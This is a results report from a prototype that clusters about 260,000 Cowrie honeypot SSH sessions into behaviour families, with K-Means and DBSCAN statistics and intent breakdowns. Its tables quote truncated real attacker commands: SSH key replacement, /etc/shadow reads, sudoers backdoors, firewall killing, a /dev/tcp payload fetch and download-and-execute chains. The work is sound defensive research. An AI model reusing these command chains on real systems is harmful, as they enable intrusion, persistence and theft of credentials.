# Clustering Prototype - Results

- Sample: 259,946 Cowrie command sessions (2026-01-07 to 2026-03-31), time-based split 70%/30% (no shuffling)
- Train: 181,962 sessions -> **400 behavior families** (models are fitted on families, weighted by sessions)
- K-Means: **k = 12**, silhouette 0.6689
- DBSCAN: eps 0.01, min_samples 10 sessions -> 53 clusters, 151 rare families (342 sessions) marked as noise
- Test: 77,984 sessions; 13,249 (17.0%) use a family never seen in train; 16 sessions are far from every cluster (distance > 95th percentile of train)
- Agreement with rule-based intent profiles (Adjusted Rand Index): **0.87** (1 = same grouping, 0 = unrelated)

## K-Means clusters

| Cluster | Sessions | Share | Families | IPs | Med. cmds | Med. gap s | Top intents | Top clients | Biggest family |
|---:|---:|---:|---:|---:|---:|---:|:---|:---|:---|
| 0 | 48,814 | 26.8% | 3 | 3,904 | 3 | 0.275 | cleanup_evasion 100%, persistence 99% | libssh 100% | `cd ~ ; chattr -ia .ssh ; lockr -ia .ssh ; lockr -ia .ssh ; cd ~ && rm -rf .ssh && mkdir .s…` |
| 1 | 72,649 | 39.9% | 21 | 73 | 1 | 0 | none | go 100%, paramiko 0% | `echo -e <STR>` |
| 2 | 36,509 | 20.1% | 18 | 1,318 | 5 | 0.001 | recon 98% | go 100%, libssh 0% | `export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:$PATH ; uname=$(u…` |
| 3 | 18,045 | 9.9% | 34 | 651 | 1 | 0 | recon 92% | go 98%, libssh 2% | `uname -s -v -n -r -m` |
| 4 | 190 | 0.1% | 5 | 99 | 10 | 0.622 | recon 99% | libssh 100% | `/ip cloud print ; /ip cloud print ; ifconfig ; uname -a ; cat /proc/cpuinfo ; ps \| grep <…` |
| 5 | 292 | 0.2% | 4 | 11 | 1 | 0 | none | paramiko 100% | `echo -n login_success` |
| 6 | 2,595 | 1.4% | 50 | 1,109 | 20 | 1.392 | recon 98%, persistence 98%, cleanup_evasion 98%, execute 95% | libssh 100% | `cd ~ ; chattr -ia .ssh ; lockr -ia .ssh ; lockr -ia .ssh ; cd ~ && rm -rf .ssh && mkdir .s…` |
| 7 | 2,812 | 1.5% | 222 | 14 | 6 | 0.002 | persistence 98%, download 92%, execute 92%, cleanup_evasion 91%, recon 91% | libssh 91%, go 9% | `uname -a ; id ; cat /etc/shadow /etc/passwd ; lscpu ; echo 'daemon ALL=(ALL) NOPASSWD: ALL…` |
| 8 | 12 | 0.0% | 1 | 2 | 7 | 0.8205 | download 100%, execute 100%, cleanup_evasion 100% | putty 100% | `wdir="/bin" ; for i in "/bin" "/home" "/root" "/tmp" "/usr" "/etc" ; do ; if [ -w $i ] ; t…` |
| 9 | 1 | 0.0% | 1 | 1 | 5 | 1.628 | download 100%, execute 100%, cryptomining 100% | other 100% | `cat echo ; nohup bash -c "exec <N><>/dev/tcp/<IP>/<N> && echo -n 'GET /linux' >&<N> && cat…` |
| 10 | 7 | 0.0% | 6 | 5 | 3 | 3.303 | recon 86% | openssh 100% | `cat /proc/cpuinfo\|grep name\|cut -f2 -d':'\|uniq -c ; uname -a ; cut -f2 -d:` |
| 11 | 36 | 0.0% | 35 | 16 | 5 | 1.603 | download 94%, execute 94% | other 100% | `echo <N> > /dev/null && cat echo` |

## Clusters vs. rule-based intent profiles (train sessions)

```
kmeans                                                     0      1      2      3    4    5     6     7   8   9   10  11
intent_profile                                                                                                          
cleanup_evasion                                           252      0      0      0    0    0     0     0   0   0   0   0
download+execute                                            0      0      0      0    0    1     0    19   0   0   0  34
download+execute+cleanup_evasion                            0      0      0      0    0    0     0    24  12   0   0   0
download+execute+cryptomining                               0      0      0      0    0    0     0     0   0   1   0   0
execute                                                     0      0      0    149    0    0    55     0   0   0   1   0
persistence                                                 0      0      0      0    0    0     0   211   0   0   0   0
persistence+cleanup_evasion                             48562      0      0      0    0    0     0     0   0   0   0   0
recon                                                       0    732  35811  16198  189    6     1     6   0   0   6   0
recon+download+execute                                      0      0      0      0    0    0     0     8   0   0   0   0
recon+download+execute+cleanup_evasion                      0      0      0      0    0    0     0     4   0   0   0   0
recon+download+execute+persistence+cleanup_evasion          0      0      0      0    0    0     0  2539   0   0   0   0
recon+execute                                               0      0    139      0    0    0     0     0   0   0   0   0
recon+execute+persistence+cleanup_evasion                   0      0      0    373    0    0  2418     0   0   0   0   0
recon+execute+persistence+cleanup_evasion+cryptomining      0      0      0      0    0    0     1     0   0   0   0   0
recon+persistence+cleanup_evasion                           0      0      0      0    0    0   120     0   0   0   0   0
unclassified                                                0  71917    559   1325    1  285     0     1   0   0   0   2
```

## Rare behavior (DBSCAN noise, top 10 by sessions)

- 9 sessions, 9 IPs, K-Means cluster 6: `cd ~ ; chattr -ia .ssh ; lockr -ia .ssh ; lockr -ia .ssh ; cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa …`
- 9 sessions, 4 IPs, K-Means cluster 2: `free -h \| head -<N>`
- 9 sessions, 2 IPs, K-Means cluster 3: `hostname <N>>/dev/null`
- 9 sessions, 9 IPs, K-Means cluster 6: `cat /proc/cpuinfo \| grep name \| wc -l ; echo <STR>\|chpasswd\|bash ; rm -rf /tmp/secure.sh ; rm -rf /tmp/aut…`
- 9 sessions, 9 IPs, K-Means cluster 6: `cd ~ ; chattr -ia .ssh ; lockr -ia .ssh ; lockr -ia .ssh ; cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa …`
- 8 sessions, 1 IPs, K-Means cluster 7: `uname -a ; cd /tmp \|\| cd /var/run \|\| cd /mnt \|\| cd /root \|\| cd / ; <DL> <URL> <N>>/dev/null ; <DL> <UR…`
- 8 sessions, 8 IPs, K-Means cluster 6: `cd ~ ; chattr -ia .ssh ; lockr -ia .ssh ; lockr -ia .ssh ; cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa …`
- 8 sessions, 8 IPs, K-Means cluster 6: `cd ~ ; chattr -ia .ssh ; lockr -ia .ssh ; lockr -ia .ssh ; cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa …`
- 8 sessions, 1 IPs, K-Means cluster 7: `cd /tmp \|\| cd /var/run \|\| cd /mnt \|\| cd /root \|\| cd / ; <DL> <URL> <N>>/dev/null ; <DL> <URL> <N>>/dev…`
- 8 sessions, 1 IPs, K-Means cluster 7: `<DL> <URL> <CHMOD_X> * ; sh ssh.sh`

## New behavior in the test period (families never seen in train, top 10)

- 12714 sessions -> cluster 2: `export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:$PATH ; uname=$(uname -s -v -n -m <N>…`
- 69 sessions -> cluster 1: `hostname ; echo <STR> ; uname -a ; echo <STR> ; whoami ; echo <STR> ; pwd ; echo <STR> ; ls -la / ; echo <STR>…`
- 67 sessions -> cluster 7: `pkill iptables -<N> ; pkill firewalld -<N> ; cd /tmp \|\| cd /var/run \|\| cd /mnt \|\| cd /root \|\| cd / ; <…`
- 42 sessions -> cluster 3: `cd /tmp ; echo uname -a > monaco ; <CHMOD_X> monaco ; ./monaco ; ./monaco`
- 25 sessions -> cluster 7: `pkill iptables -<N> ; pkillfirewalld -<N> ; cd /tmp \|\| cd /var/run \|\| cd /mnt \|\| cd /root \|\| cd / ; ; …`
- 23 sessions -> cluster 7: `pkill iptables -<N> ; pkill firewalld -<N> ; cd /tmp \|\| cd /var/run \|\| cd /mnt \|\| cd /root \|\| cd / ; b…`
- 22 sessions -> cluster 7: `echo Tux:) ; pkill iptables -<N> ; pkillfirewalld -<N> ; cd /tmp \|\| cd /var/run \|\| cd /mnt \|\| cd /root \…`
- 9 sessions -> cluster 1: `echo OKTEST123`
- 6 sessions -> cluster 8 **far from all clusters**: `#!sh ; ; wdir="/tmp" ; for i in "/tmp" <STR> <STR> "/usr" "/bin" "/home" "/root" ; do ; if [ -w "$i" ] ; then …`
- 5 sessions -> cluster 7: `pkill iptables -<N> ; pkill firewalld -<N> ; <DL> sshbins.sh <URL> <DL> <URL> <CHMOD_X> sshbins.sh ; sh sshbin…`

*Clusters are groups of similar behavior, not proof that the same actor is behind them. Intent profiles are heuristics from db_analyzer.py, not ground truth.*